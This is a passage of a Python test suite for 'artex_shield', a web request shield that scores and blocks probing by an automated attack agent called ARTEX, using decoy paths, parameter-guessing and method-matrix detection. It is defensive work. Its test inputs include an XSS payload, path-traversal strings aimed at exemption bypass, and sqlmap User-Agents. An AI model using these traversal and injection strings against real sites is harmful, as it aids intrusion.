        s, c = shield()
        d = self.answer(s, c, "/api/items",
                        [("GET", 200), ("POST", 404), ("PUT", 404), ("PATCH", 501), ("DELETE", 404)])
        self.assertAlmostEqual(d.score, 40, delta=1)
        # A path that is not there at all: GET's 404 starts the watch.
        s, c = shield()
        d = self.answer(s, c, "/api/hidden", [("GET", 404), ("HEAD", 404), ("POST", 404), ("OPTIONS", 404)])
        self.assertAlmostEqual(d.score, 40, delta=1)

    def test_only_answers_inside_the_window_add_up(self):
        s, c = shield()
        self.answer(s, c, "/api/items", self.MATRIX[:4])
        c.t += 301
        d = self.answer(s, c, "/api/items", self.MATRIX[4:5])
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_requests_a_page_forced_are_not_counted(self):
        s, c = shield()
        forced = {"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty"}
        d = self.answer(s, c, "/api/items", self.MATRIX, headers=forced)
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_interleaved_over_many_routes_is_still_seen(self):
        # Each method across every route, then the next method.
        events = []
        s, c = shield(mode="monitor", on_event=events.append)
        routes = [f"/api/r{i}" for i in range(20)]
        for method, status in self.MATRIX:
            for route in routes:
                c.t += 1.3
                d = s.check(self.IP, method, route, headers=BROWSER)
                s.observe(self.IP, route, status, d.induced, "", d.method)
        self.assertIn(self.IP, s.blocklist())
        scored = [e for e in events if "behavior:method-matrix" in e["hits"]]
        self.assertEqual(len(scored), 3)                     # then blocked: monitor mode lets it carry on
        block = next(e for e in events if e["action"] == "block")
        self.assertEqual(block["hits"], ["behavior:method-matrix"])

    def test_memory_per_client_is_capped(self):
        s, c = shield()
        self.answer(s, c, "/", [("GET", 200)])
        for i in range(300):
            c.t += 0.1
            d = s.check(self.IP, "POST", f"/api/form-{i}", headers=BROWSER)
            s.observe(self.IP, f"/api/form-{i}", 201, d.induced, "", d.method)
        self.assertEqual(len(s._tracks[self.IP].matrix_keys), core._MATRIX_MEMORY)

    def test_the_threshold_is_configurable(self):
        s, c = shield(method_matrix_threshold=6)
        self.assertEqual(self.answer(s, c, "/api/items", self.MATRIX).score, 0)
        d = self.answer(s, c, "/api/items", [("HEAD", 405), ("PUT", 405)])
        self.assertAlmostEqual(d.score, 40, delta=1)                  # 6 tried, 5 turned down
        s, c = shield(method_matrix_threshold=0)
        self.assertEqual(self.answer(s, c, "/api/items", self.MATRIX).score, 0)
        for bad in ({"method_matrix_threshold": -1}, {"method_matrix_threshold": 1}, {"method_matrix_window": 0}):
            with self.assertRaises(ValueError, msg=bad):
                Config(**bad)


class ParameterGuessing(unittest.TestCase):
    """Many different query parameter names sent to one path, none of them
    names the site's own pages use: someone looking for hidden parameters."""
    IP = "203.0.113.190"
    GUESSES = ["debug", "admin", "test", "internal", "preview", "role", "isAdmin", "dev", "trace", "verbose",
               "format", "callback", "user_id", "token", "raw", "export", "config", "env", "mode", "beta"]
    OWN = {"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"}

    def ask(self, s, c, path, queries, gap=1.0, ip=IP, headers=None):
        """Each query string as a GET of `path`, answered 200; then a GET of /
        to read the score. The gaps vary, so the cadence sensor stays out of it."""
        for i, query in enumerate(queries):
            c.t += gap * (0.2 + 2 * ((i * 0.37) % 1.0))
            s.check(ip, "GET", path, query, dict(BROWSER, **(headers or {})))
        c.t += 1
        return s.check(ip, "GET", "/", headers=BROWSER)

    def one_each(self, names, value="1"):
        return [f"{n}={value}" for n in names]

    def test_twelve_names_the_site_does_not_use_are_a_hard_signal(self):
        s, c = shield()
        d = self.ask(s, c, "/api/items", self.one_each(self.GUESSES[:11]))
        self.assertEqual((d.action, d.score), ("pass", 0))
        d = self.ask(s, c, "/api/items", self.one_each(self.GUESSES[11:12]))
        self.assertEqual(d.action, "pass")                             # 40: not enough on its own to throttle
        self.assertAlmostEqual(d.score, 40, delta=1)
        self.assertEqual(s._tracks[self.IP].soft_points, 0)

    def test_two_paths_throttle(self):
        s, c = shield()
        self.ask(s, c, "/api/items", self.one_each(self.GUESSES[:12]))
        self.assertEqual(self.ask(s, c, "/api/users", self.one_each(self.GUESSES[:12])).action, "throttle")

    def test_one_request_with_many_names_is_one_signal(self):
        s, c = shield()
        d = self.ask(s, c, "/api/items", ["&".join(f"p{i}=x7f3" for i in range(300))])
        self.assertAlmostEqual(d.score, 40, delta=1)

    def test_names_the_sites_own_pages_send_never_count(self):
        facets = ["color", "size", "brand", "price_min", "price_max", "rating", "in_stock", "material", "fit",
                  "sleeve", "pattern", "season", "occasion", "width", "heel"]
        for own in (self.OWN, {"Referer": "https://shop.example/category/shoes", "Host": "shop.example"}):
            s, c = shield()
            # A visitor clicks through the filters on the site...
            self.ask(s, c, "/category/shoes", ["&".join(f"{f}=a" for f in facets)], ip="198.51.100.20", headers=own)
            # ...so a crawler that follows those links later sends names the site uses: even on another path.
            d = self.ask(s, c, "/category/boots", self.one_each(facets), gap=2.0)
            self.assertEqual((d.action, d.score), ("pass", 0), own)
        # A Referer from another site, or a request typed in, teaches nothing.
        s, c = shield()
        self.ask(s, c, "/category/shoes", ["&".join(f"{f}=a" for f in facets)], ip="198.51.100.20",
                 headers={"Referer": "https://elsewhere.example/", "Host": "shop.example"})
        self.ask(s, c, "/category/shoes", ["&".join(f"{f}=a" for f in facets)], ip="198.51.100.21",
                 headers={"Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"})
        self.assertAlmostEqual(self.ask(s, c, "/category/boots", self.one_each(facets)).score, 40, delta=1)

    def test_a_request_from_the_sites_pages_teaches_at_most_sixteen_names(self):
        s, c = shield()
        names = [f"field{i}" for i in range(40)]
        self.ask(s, c, "/form", ["&".join(f"{n}=a" for n in names)], ip="198.51.100.22", headers=self.OWN)
        self.assertEqual(self.ask(s, c, "/form", self.one_each(names[:16])).score, 0)
        self.assertAlmostEqual(self.ask(s, c, "/form", self.one_each(names[16:28])).score, 40, delta=1)

    def test_a_name_stays_known_for_a_week_after_the_site_last_sent_it(self):
        s, c = shield()
        own = ["&".join(f"{n}=1" for n in self.GUESSES[:12])]
        self.ask(s, c, "/a", own, ip="198.51.100.23", headers=self.OWN)
        # Sent again by the site's pages half a day later: renewed at most once a day, so not this time.
        c.t += 12 * 3600
        self.ask(s, c, "/a", own, ip="198.51.100.23", headers=self.OWN)
        c.t += 5.5 * 86400
        self.assertEqual(self.ask(s, c, "/b", self.one_each(self.GUESSES[:12])).score, 0)
        c.t += 25 * 3600                                               # a week and an hour after the first
        d = self.ask(s, c, "/c", self.one_each(self.GUESSES[:12]), ip="203.0.113.191")
        self.assertAlmostEqual(d.score, 40, delta=1)

    def test_tracking_tags_and_cache_busters_never_count(self):
        s, c = shield()
        tags = ["utm_source", "utm_medium", "utm_campaign", "utm_term", "utm_content", "UTM_ID", "mtm_kwd",
                "pk_campaign", "hsa_acc", "fbclid", "gclid", "gbraid", "msclkid", "_ga", "_gl", "mc_cid", "ttclid"]
        busters = ["_", "cb", "v", "ver", "t", "ts", "_dc", "nocache", "rand", "1700000000123", "deadbeef0042",
                   "v2.4.1", "20261201"]
        d = self.ask(s, c, "/landing", self.one_each(tags) + self.one_each(busters) + [f"{n}" for n in busters])
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_search_pages_never_count(self):
        s, c = shield()
        filters = self.GUESSES[:14]
        for path in ("/search", "/Search.php", "/api/v2/search/", "/shop/results"):
            self.assertEqual(self.ask(s, c, path, self.one_each(filters)).score, 0, path)
        # Any page asked with a search box's words is a search.
        for word in ("q", "query", "s", "keyword", "search"):
            d = self.ask(s, c, "/products", [f"{word}=boots&{f}=1" for f in filters])
            self.assertEqual(d.score, 0, word)
        # Without one, the same page is not.
        self.assertAlmostEqual(self.ask(s, c, "/products", self.one_each(filters)).score, 40, delta=1)

    def test_each_name_counts_once_and_only_on_its_path(self):
        s, c = shield()
        d = self.ask(s, c, "/api/items", self.one_each(self.GUESSES[:11]) * 5)
        self.assertEqual((d.action, d.score), ("pass", 0))
        for i, name in enumerate(self.GUESSES):
            d = self.ask(s, c, f"/api/thing-{i}", [f"{name}=1&{self.GUESSES[i - 1]}=1"], gap=2.0)
        self.assertEqual((d.action, d.score), ("pass", 0))

    def test_only_names_inside_the_window_add_up(self):
        s, c = shield()
        self.ask(s, c, "/api/items", self.one_each(self.GUESSES[:11]))
        c.t += 601
        self.assertEqual(self.ask(s, c, "/api/items", self.one_each(self.GUESSES[11:12])).score, 0)

    def test_page_assets_and_ignored_prefixes_never_count(self):
        s, c = shield(enum_ignore_prefixes=["/reports"])
        for path in ("/static/app.js", "/img/logo.png", "/reports/sales"):
            self.assertEqual(self.ask(s, c, path, self.one_each(self.GUESSES)).score, 0, path)

    def test_requests_a_page_forced_are_not_counted(self):
        s, c = shield()
        forced = {"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors", "Sec-Fetch-Dest": "image"}
        self.assertEqual(self.ask(s, c, "/api/items", self.one_each(self.GUESSES), headers=forced).score, 0)

    def test_memory_per_client_is_capped(self):
        s, c = shield()
        for i in range(40):
            self.ask(s, c, f"/api/thing-{i}", [f"{self.GUESSES[i % 20]}=1"], gap=0.5)
        self.assertEqual(len(s._tracks[self.IP].param_keys), core._PARAM_MEMORY)

    def test_known_names_are_capped(self):
        s, c = shield()
        for i in range(core._KNOWN_MEMORY // 16 + 2):
            self.ask(s, c, "/form", ["&".join(f"f{i}x{j}=1" for j in range(16))], gap=0.01, ip="198.51.100.24",
                     headers=self.OWN)
        self.assertEqual(len(s._known), core._KNOWN_MEMORY)
        self.assertNotIn(hash("f0x0"), s._known)                      # the oldest went first

    def test_the_threshold_is_configurable(self):
        s, c = shield(param_guess_threshold=4)
        self.assertAlmostEqual(self.ask(s, c, "/api/items", self.one_each(self.GUESSES[:4])).score, 40, delta=1)
        s, c = shield(param_guess_threshold=0)
        self.assertEqual(self.ask(s, c, "/api/items", self.one_each(self.GUESSES)).score, 0)
        for bad in ({"param_guess_threshold": -1}, {"param_guess_threshold": 1}, {"param_guess_threshold": 65},
                    {"param_guess_window": 0}):
            with self.assertRaises(ValueError, msg=bad):
                Config(**bad)


class OpeningProbe(unittest.TestCase):
    """ARTEX's opening probe (server/target_fingerprint.go): the target fetched,
    then HEAD on /login, /signup, /app and /docs, a GET after a 405, inside 4 s."""
    IP = "203.0.113.200"
    GO = {"User-Agent": "Go-http-client/1.1", "Accept-Encoding": "gzip"}    # what ARTEX's probe sends

    def probe(self, s, c, headers=BROWSER, paths=signatures.OPENING_PROBE_PATHS, refused=(), gap=0.3, root="/",
              ip=IP):
        """The probe as ARTEX sends it; returns the decision on its last HEAD."""
        c.t += 1
        d = s.check(ip, "GET", root, headers=headers)
        for path in paths:
            c.t += gap
            d = head = s.check(ip, "HEAD", path, headers=headers)
            if path in refused:                                        # HEAD answered 405: GET it instead
                c.t += gap
                d = s.check(ip, "GET", path, headers=headers)
                self.assertEqual(d.hits, [])
        return head

    def test_alone_it_is_soft(self):
        s, c = shield()
        d = self.probe(s, c)
        self.assertEqual(d.hits, ["artex:opening-probe"])
        self.assertEqual((d.action, d.score), ("pass", 40))            # a soft signal cannot throttle on its own
        self.assertEqual((s._tracks[self.IP].hard, s._tracks[self.IP].soft_points), (0, 40))
        c.t += 120
        d = self.probe(s, c)                                           # soft: once per half-life
        self.assertEqual(d.hits, [])
        self.assertLess(d.score, 40)

    def test_with_any_other_signal_it_is_hard(self):
        # As ARTEX sends it: Go's own User-Agent, a soft signal of its own, already on the first request.
        s, c = shield()
        d = self.probe(s, c, headers=self.GO)
        self.assertEqual((d.action, d.hits), ("throttle", ["artex:opening-probe"]))
        self.assertAlmostEqual(s._tracks[self.IP].hard, 40, delta=1)
        # Or a signal on the request that ends it.
        s, c = shield()
        c.t += 1
        s.check(self.IP, "GET", "/", headers=BROWSER)
        for path in signatures.OPENING_PROBE_PATHS[:3]:
            c.t += 0.3
            s.check(self.IP, "HEAD", path, headers=BROWSER)
        c.t += 0.3
        d = s.check(self.IP, "HEAD", "/docs", "q=<script>alert(1)</script>", headers=BROWSER)
        self.assertEqual(sorted(d.hits), ["artex:opening-probe", "payload:xss"])
        self.assertEqual(s._tracks[self.IP].soft_points, 0)

    def test_a_get_after_a_405_and_any_order_are_still_it(self):
        s, c = shield()
        d = self.probe(s, c, paths=("/docs", "/app", "/signup", "/login"), refused=("/app", "/login"))
        self.assertEqual(d.hits, ["artex:opening-probe"])
        # The target may be a page and not the root.
        s, c = shield()
        self.assertEqual(self.probe(s, c, root="/console").hits, ["artex:opening-probe"])

    def test_only_inside_the_window(self):
        s, c = shield()
        d = self.probe(s, c, gap=2.6)                                  # 10.4 s from the page fetch to the last HEAD
        self.assertEqual((d.hits, d.score), ([], 0))
        # The window opens at the first page fetch, and a later one inside it does not open it again.
        s, c = shield()
        c.t += 1
        s.check(self.IP, "GET", "/", headers=BROWSER)
        c.t += 8                                                       # another page 9 s after it, then the
        d = self.probe(s, c, root="/about", gap=0.6)                   # HEADs from 9.6 s to 11.4 s after it
        self.assertEqual(d.hits, [])

    def test_part_of_it_pages_fetched_and_heads_with_no_page_first_are_not_it(self):
        s, c = shield()
        self.assertEqual(self.probe(s, c, paths=signatures.OPENING_PROBE_PATHS[:3]).score, 0)
        s, c = shield()
        for path in ("/",) + signatures.OPENING_PROBE_PATHS:            # a visitor clicking through them
            c.t += 0.5
            d = s.check(self.IP, "GET", path, headers=BROWSER)
        self.assertEqual((d.hits, d.score), ([], 0))
        s, c = shield()
        for path in signatures.OPENING_PROBE_PATHS:                     # HEADs with no page fetched first
            c.t += 0.3
            d = s.check(self.IP, "HEAD", path, headers=BROWSER)
        self.assertEqual((d.hits, d.score), ([], 0))

    def test_a_link_checker_with_its_own_name_is_not_stopped(self):
        # It fetches the home page, then HEADs every link on it, these four among them.
        s, c = shield()
        checker = {"User-Agent": "LinkChecker/10.2 (+https://linkchecker.github.io/linkchecker/)"}
        d = self.probe(s, c, headers=checker,
                       paths=("/about", "/login", "/pricing", "/signup", "/app", "/blog", "/docs"))
        self.assertEqual(d.action, "pass")
        self.assertEqual(s._tracks[self.IP].hard, 0)

    def test_the_window_is_configurable(self):
        s, c = shield(opening_probe_window=30)
        self.assertEqual(self.probe(s, c, gap=2.6).hits, ["artex:opening-probe"])
        s, c = shield(opening_probe_window=0)
        self.assertEqual(self.probe(s, c, headers=self.GO).hits, [])
        with self.assertRaises(ValueError):
            Config(opening_probe_window=-1)


class DebugBuild(unittest.TestCase):
    """A decoy download: a debug build of a Windows agent, the kind of file
    ARTEX's ghidra skill takes apart (skills/ghidra/SKILL.md), mentioned only in
    robots.txt, an HTML comment and the JS bundle."""
    IP = "203.0.113.210"
    BUILD = make_debug_build("a-long-random-secret-you-keep")

    def test_fetching_it_blocks_at_once(self):
        for method in ("GET", "HEAD"):
            s, c = shield(debug_build_paths=[self.BUILD])
            d = s.check(self.IP, method, self.BUILD, headers=BROWSER)
            self.assertEqual((d.action, d.hits), ("block", ["decoy:debug-build"]), method)
            c.t += 60
            self.assertEqual(s.check(self.IP, "GET", "/", headers=BROWSER).action, "block")

    def test_whatever_the_block_score(self):
        s, _ = shield(debug_build_paths=[self.BUILD], block_score=250, throttle_score=120)
        d = s.check(self.IP, "GET", self.BUILD, headers=BROWSER)
        self.assertEqual((d.action, d.score), ("block", 250))

    def test_the_path_is_matched_as_the_shield_reads_paths(self):
        s, _ = shield(debug_build_paths=[self.BUILD])
        quoted = self.BUILD.replace("debug", "%64ebug").replace("/agent", "//agent")
        self.assertEqual(s.check(self.IP, "GET", quoted, "x=1", headers=BROWSER).action, "block")
        s, _ = shield(debug_build_paths=[self.BUILD])
        self.assertEqual(s.check(self.IP, "GET", self.BUILD + ".sig", headers=BROWSER).action, "pass")

    def test_monitor_mode_decides_but_lets_it_through(self):
        s, _ = shield(debug_build_paths=[self.BUILD], mode="monitor")
        d = s.check(self.IP, "GET", self.BUILD, headers=BROWSER)
        self.assertEqual((d.action, d.stop), ("block", False))

    def test_a_page_that_makes_browsers_fetch_it_gets_the_request_refused_not_the_visitor_blocked(self):
        s, c = shield(debug_build_paths=[self.BUILD])
        forced = dict(BROWSER, **{"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors",
                                  "Sec-Fetch-Dest": "image"})
        self.assertEqual(s.check(self.IP, "GET", self.BUILD, headers=forced).action, "refuse")
        c.t += 1
        self.assertEqual(s.check(self.IP, "GET", "/", headers=BROWSER).action, "pass")

    def test_one_string_instead_of_a_list_is_refused(self):
        with self.assertRaises(ValueError):
            Config(debug_build_paths=self.BUILD)

    def test_the_derivation_and_what_to_plant(self):
        self.assertEqual(make_debug_build("a-long-random-secret-you-keep"), self.BUILD)
        self.assertNotEqual(make_debug_build("another secret"), self.BUILD)
        self.assertRegex(self.BUILD, r"^/downloads/agent-[2-4]\.\d{1,2}\.\d{1,2}-win64-debug-[0-9a-f]{8}\.zip$")
        self.assertIn(f"Disallow: {self.BUILD}\n", robots_txt_block(make_canaries("x") + [self.BUILD]))
        html = debug_build_html(self.BUILD)
        self.assertTrue(html.startswith("<!--") and html.endswith("-->") and self.BUILD in html)
        self.assertEqual(debug_build_js(self.BUILD), f'var __debugBuild = "{self.BUILD}";')


class ArchiveTripwire(unittest.TestCase):
    """A path a web archive captured and the site no longer has or links to.
    ARTEX's bbot-recon skill reads a domain's archived URLs with bbot's
    wayback module (skills/bbot-recon/SKILL.md, Recipe 2), so only a client
    working from that list knows it."""
    IP = "203.0.113.230"
    PATH = make_archive_path("a-long-random-secret-you-keep")

    def test_off_by_default(self):
        self.assertEqual(Config().archive_paths, [])
        s, _ = shield()
        self.assertEqual(s.check(self.IP, "GET", self.PATH, headers=BROWSER).action, "pass")

    def test_a_request_for_it_blocks_at_once(self):
        for method in ("GET", "HEAD", "POST"):
            s, c = shield(archive_paths=[self.PATH])
            self.assertEqual(s.check(self.IP, "GET", "/", headers=BROWSER).action, "pass")
            d = s.check(self.IP, method, self.PATH, headers=BROWSER)
            self.assertEqual((d.action, d.hits), ("block", ["decoy:archive-url"]), method)
            c.t += 60
            self.assertEqual(s.check(self.IP, "GET", "/", headers=BROWSER).action, "block")

    def test_the_path_is_matched_as_the_shield_reads_paths(self):
        s, _ = shield(archive_paths=[self.PATH])
        quoted = self.PATH.replace("/", "//", 1).replace("-", "%2D", 1)
        self.assertEqual(s.check(self.IP, "GET", quoted, "from=wayback", headers=BROWSER).action, "block")
        s, _ = shield(archive_paths=[self.PATH])
        for near in (self.PATH + "x", self.PATH.rsplit("/", 1)[0], self.PATH + "/more"):
            self.assertEqual(s.check(self.IP, "GET", near, headers=BROWSER).action, "pass", near)

    def test_monitor_mode_decides_but_lets_it_through(self):
        s, _ = shield(archive_paths=[self.PATH], mode="monitor")
        d = s.check(self.IP, "GET", self.PATH, headers=BROWSER)
        self.assertEqual((d.action, d.stop, d.hits), ("block", False, ["decoy:archive-url"]))

    def test_a_page_that_makes_browsers_fetch_it_gets_the_request_refused_not_the_visitor_blocked(self):
        s, c = shield(archive_paths=[self.PATH])
        forced = dict(BROWSER, **{"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "no-cors",
                                  "Sec-Fetch-Dest": "image"})
        self.assertEqual(s.check(self.IP, "GET", self.PATH, headers=forced).action, "refuse")
        c.t += 1
        self.assertEqual(s.check(self.IP, "GET", "/", headers=BROWSER).action, "pass")

    def test_an_allowlisted_address_or_an_exempt_path_is_not_scored(self):
        s, _ = shield(archive_paths=[self.PATH], allow_cidrs=["203.0.113.0/24"])
        self.assertEqual(s.check(self.IP, "GET", self.PATH, headers=BROWSER).action, "pass")
        s, _ = shield(archive_paths=[self.PATH], exempt_paths=[self.PATH.rsplit("/", 1)[0]])
        self.assertEqual(s.check(self.IP, "GET", self.PATH, headers=BROWSER).action, "pass")

    def test_settings(self):
        for bad in (self.PATH, ["legacy/admin"], ["/"], [""]):
            with self.assertRaises(ValueError, msg=repr(bad)):
                Config(archive_paths=bad)
        Config(archive_paths=[self.PATH, "/old/staff/"])

    def test_the_path_and_the_addresses_to_open(self):
        self.assertEqual(make_archive_path("a-long-random-secret-you-keep"), self.PATH)
        self.assertNotEqual(make_archive_path("a-long-random-secret-you-keep", 1), self.PATH)
        self.assertNotEqual(make_archive_path("another secret"), self.PATH)
        self.assertRegex(self.PATH, r"^/[a-z]+(/[a-z]+)?-[0-9a-f]{10}/[a-z0-9/]+$")
        made = {make_archive_path() for _ in range(20)}                 # no secret: at random
        self.assertEqual(len(made), 20)
        for p in made:
            self.assertRegex(p, r"^/[a-z/]+-[0-9a-f]{10}/[a-z0-9/]+$")
        save, index = archive_urls("https://WWW.Example.com/", "/legacy/admin-0123456789/login")
        self.assertEqual(save, "https://web.archive.org/save/https://www.example.com/legacy/admin-0123456789/login")
        self.assertEqual(index, "https://web.archive.org/cdx/search/cdx?url=www.example.com/legacy/admin-0123456789/"
                                "login&output=txt")
        for site in ("www.example.com", "https://www.example.com/blog", "ftp://example.com", "https://u:p@x.example"):
            with self.assertRaises(ValueError, msg=site):
                archive_urls(site, self.PATH)
        with self.assertRaises(ValueError):
            archive_urls("https://www.example.com", "legacy/admin")
        page = archive_page()
        self.assertTrue(page.startswith("<!doctype html>") and "<script" not in page and "http" not in page)

    def test_the_command_prints_the_steps_and_connects_nowhere(self):
        import contextlib
        import socket
        from artex_shield import cli
        out = io.StringIO()
        refuse = mock.patch.object(socket, "create_connection", side_effect=AssertionError("connected"))
        env = mock.patch.dict(os.environ, {"ARTEX_SHIELD_ARCHIVE_SECRET": "a-long-random-secret-you-keep"})
        with refuse, env, contextlib.redirect_stdout(out):
            self.assertEqual(cli.main(["archive-tripwire", "https://www.example.com"]), 0)
        text = out.getvalue()
        self.assertIn(f"path: {self.PATH}\n", text)
        self.assertIn(f"https://web.archive.org/save/https://www.example.com{self.PATH}", text)
        self.assertIn("minutes to days", text)
        self.assertIn(f'Config(archive_paths=["{self.PATH}"]', text)
        with mock.patch.dict(os.environ, {"ARTEX_SHIELD_ARCHIVE_SECRET": "short"}), self.assertRaises(SystemExit):
            cli.main(["archive-tripwire", "https://www.example.com"])
        with mock.patch.dict(os.environ, {"ARTEX_SHIELD_ARCHIVE_SECRET": ""}), self.assertRaises(SystemExit), \
                contextlib.redirect_stdout(io.StringIO()):
            cli.main(["archive-tripwire", "www.example.com"])


class StrikeMemory(unittest.TestCase):
    """ARTEX resumes a paused or interrupted task where it left off, days later
    if need be (server/engine.go, agent/planner.go). An address's blocks are
    remembered for strike_memory after the last one ends, also once its track is
    pushed out of the table, so the resumed campaign gets the doubled block."""
    IP = "203.0.113.220"
    SCANNER = {"User-Agent": "sqlmap/1.8.4#stable"}

    def strike(self, s, c, ip=IP):
        """A request that blocks; returns how long the block lasts."""
        d = s.check(ip, "GET", "/", headers=self.SCANNER)
        self.assertEqual(d.action, "block")
        return s.blocklist()[ip] - c.t

    def push_out(self, s, c, n=3):
        for i in range(n):
            s.check(f"198.51.100.{100 + i}", "GET", "/", headers=BROWSER)

    def test_a_campaign_resumed_after_its_track_is_pushed_out_gets_the_doubled_block(self):
        s, c = shield(max_tracks=2)
        self.assertEqual(self.strike(s, c), 3600)
        c.t += 2 * 86400                                               # paused for two days
        self.push_out(s, c)
        self.assertNotIn(self.IP, s._tracks)
        self.assertEqual(self.strike(s, c), 7200)
        c.t += 3 * 86400
        self.push_out(s, c)
        self.assertEqual(self.strike(s, c), 14400)

    def test_up_to_the_longest_block(self):
        s, c = shield()
        lengths = []
        for _ in range(7):
            lengths.append(self.strike(s, c))
            c.t += lengths[-1] + 600
        self.assertEqual(lengths, [3600, 7200, 14400, 28800, 57600, 86400, 86400])

    def test_a_week_after_its_last_block_ends_the_next_is_a_first_one(self):
        s, c = shield(max_tracks=2)
        self.assertEqual(self.strike(s, c), 3600)
        c.t += 3600 + 7 * 86400 - 60                                   # a minute before it is forgotten
        self.assertEqual(self.strike(s, c), 7200)
        c.t += 7200 + 7 * 86400 + 1                                    # a second after
        self.push_out(s, c)
        self.assertEqual(self.strike(s, c), 3600)
        s, c = shield()                                                # the same with the track still there
        self.strike(s, c)
        c.t += 3600 + 7 * 86400 + 1
        self.assertEqual(self.strike(s, c), 3600)

    def test_unblock_forgets_them(self):
        s, c = shield(max_tracks=2)
        self.strike(s, c)
        c.t += 600
        self.assertTrue(s.unblock(self.IP))
        c.t += 600
        self.assertEqual(self.strike(s, c), 3600)

    def test_the_period_is_configurable(self):
        s, c = shield(strike_memory=86400)
        self.strike(s, c)
        c.t += 3600 + 86400 + 1
        self.assertEqual(self.strike(s, c), 3600)
        s, c = shield(strike_memory=0)                                 # every block a first one, once the last ends
        self.strike(s, c)
        c.t += 3601
        self.assertEqual(self.strike(s, c), 3600)
        for bad in ({"strike_memory": -1}, {"max_strike_memory": 0}):
            with self.assertRaises(ValueError, msg=bad):
                Config(**bad)

    def test_strike_memory_is_capped(self):
        s, c = shield(max_tracks=1, max_strike_memory=3)
        for i in range(5):
            self.strike(s, c, ip=f"203.0.113.{230 + i}")
        self.assertEqual(len(s._strikes), 3)
        c.t += 7200
        self.assertEqual(self.strike(s, c, ip="203.0.113.230"), 3600)  # pushed out of the memory as well
        self.assertEqual(self.strike(s, c, ip="203.0.113.234"), 7200)


class ExemptPaths(unittest.TestCase):
    """Issue 14: an exemption covers a path and what is under it, nothing else."""
    BAD = {"User-Agent": "sqlmap/1.9"}

    def test_exemption_stops_at_the_segment_boundary(self):
        s, _ = shield(exempt_paths=["/static", "/healthz", "/assets/"])
        for path in ["/static", "/static/", "/static/app.js", "/static/css/site.css", "/healthz", "/assets/logo.png",
                     "/assets"]:
            self.assertEqual(s.check("203.0.113.90", "GET", path, headers=self.BAD).action, "pass", path)
        for path in ["/static-admin/users", "/staticfiles", "/healthz-internal", "/healthzz", "/assetsx",
                     "/api/static/x", "/static/../api/items", "/static/..%2fapi/items", "/static/%2e%2e/api/items",
                     "/static/..\\api", "/%73tatic/app.js", "/static/.."]:
            s2, _ = shield(exempt_paths=["/static", "/healthz", "/assets/"])
            self.assertEqual(s2.check("203.0.113.91", "GET", path, headers=self.BAD).action, "block", path)

    def test_a_climb_in_another_servers_spelling_is_under_nothing(self):
        # Tomcat, Jetty and Spring drop ";param" from a segment, so "..;" climbs
        # there; some servers stop at a NUL, or trim dots and spaces.
        for path in ["/static/..;/api/items", "/static/..;jsessionid=1/api", "/static/%2e%2e;/api", "/static/..%00/api",
                     "/static/.../api", "/static/.. /api", "/static/..+/api", "/static/..;", "/static/%252e%252e;/api"]:
            s, _ = shield(exempt_paths=["/static"])
            self.assertEqual(s.check("203.0.113.92", "GET", path, headers=self.BAD).action, "block", path)
        s, _ = shield(exempt_paths=["/static"])
        for path in ["/static/app.js;v=2", "/static/..x/a.js", "/static/a..b.css", "/static/.well-known", "/static/x..",
                     "/static/./app.js"]:
            self.assertEqual(s.check("203.0.113.93", "GET", path, headers=self.BAD).action, "pass", path)

    def test_a_blocked_client_stays_blocked_on_an_exempt_path(self):
        for mode in ("enforce", "monitor"):
            s, _ = shield(mode=mode, exempt_paths=["/static"])
            self.assertEqual(s.check("203.0.113.94", "GET", "/static/app.js", headers=BROWSER).action, "pass")
            s.check("203.0.113.94", "GET", "/", headers=self.BAD)                     # blocked for this
            d = s.check("203.0.113.94", "GET", "/static/app.js", headers=BROWSER)
            self.assertEqual((d.action, d.hits, d.stop), ("block", ["blocklist"], mode == "enforce"), mode)
            self.assertEqual(s._tracks["203.0.113.94"].score, 0, mode)                # and still not scored there
            self.assertEqual(s.check("203.0.113.95", "GET", "/static/app.js", headers=self.BAD).action, "pass", mode)

    def test_an_allowlisted_address_is_never_blocked_even_inside_a_blocked_network(self):
        s, _ = shield(allow_cidrs=["2001:db8:7:1::/64"], exempt_paths=["/static"], v6_escalate_after=2)
        for net in ("2001:db8:7:2::1", "2001:db8:7:3::1"):                       # two /64s: their /56 is blocked
            s.check(net, "GET", "/", headers=self.BAD)
        self.assertIn("2001:db8:7::/56", s.blocklist())
        self.assertEqual(s.check("2001:db8:7:4::1", "GET", "/static/app.js", headers=BROWSER).action, "block")
        for path in ("/", "/static/app.js"):
            self.assertEqual(s.check("2001:db8:7:1::1", "GET", path, headers=BROWSER).action, "pass", path)

    def test_404s_next_to_an_exempt_path_are_still_counted(self):
        s, c = shield(exempt_paths=["/static"])
        visit = wsgi_site(s)
        for i in range(15):
            c.t += 1
            visit(f"/static-old/guess-{i}")
        self.assertEqual(s._tracks["192.0.2.200"].score, 40)

    def test_exemptions_that_would_cover_everything_are_refused(self):
        for bad in ["", "/", "//", "static", " /static", "*"]:
            with self.assertRaises(ValueError, msg=repr(bad)):
                Config(exempt_paths=[bad])
        with self.assertRaises(ValueError):
            Config(exempt_paths="/static")        # a bare string would be read letter by letter
        Config(exempt_paths=["/static", "/healthz/"])


SCANNER = {"User-Agent": "sqlmap/1.9"}


class Export(unittest.TestCase):
    """Issue 8: the deny file is what the edge enforces, so it has to be right."""

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.path = os.path.join(self.dir.name, "deny.conf")

    def read(self):
        with open(self.path) as f:
            return f.read()

    def test_workers_sharing_a_file_keep_each_others_blocks(self):
        a, _ = shield(blocklist_export_path=self.path)            # two worker processes, one file
        b, _ = shield(blocklist_export_path=self.path)
        a.check("203.0.113.1", "GET", "/", headers=SCANNER)
        b.check("203.0.113.2", "GET", "/", headers=SCANNER)
        a.check("2001:db8::1", "GET", "/", headers=SCANNER)
        self.assertEqual(self.read(), "deny 2001:db8::/64;\ndeny 203.0.113.1;\ndeny 203.0.113.2;\n")

    def test_expired_blocks_leave_the_file(self):
